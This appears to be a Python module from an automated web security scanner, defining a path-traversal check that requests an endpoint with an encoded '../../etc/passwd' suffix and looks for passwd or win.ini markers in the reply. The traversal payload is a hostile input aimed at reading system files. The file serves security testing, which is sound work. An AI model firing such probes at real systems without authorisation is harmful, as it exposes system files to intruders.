from __future__ import annotations

from urllib.parse import urlparse, urlunparse

import requests

from discovery.crawler import DiscoveredEndpoint
from executor.base import RawResult, response_text


class PathTraversalExecutor:
    name = "path-traversal"

    def execute(
        self, endpoint: DiscoveredEndpoint, session: requests.Session, *, timeout: float
    ) -> RawResult:
        parsed = urlparse(endpoint.url)
        probe = urlunparse(
            parsed._replace(path=parsed.path.rstrip("/") + "/..%2f..%2fetc%2fpasswd")
        )
        response = session.get(probe, timeout=timeout)
        vulnerable = any(
            marker in response_text(response)
            for marker in ("root:x:0:0:", "[extensions]")
        )
        return RawResult(
            self.name,
            endpoint,
            not vulnerable,
            "traversal marker observed" if vulnerable else "no traversal marker observed",
        )
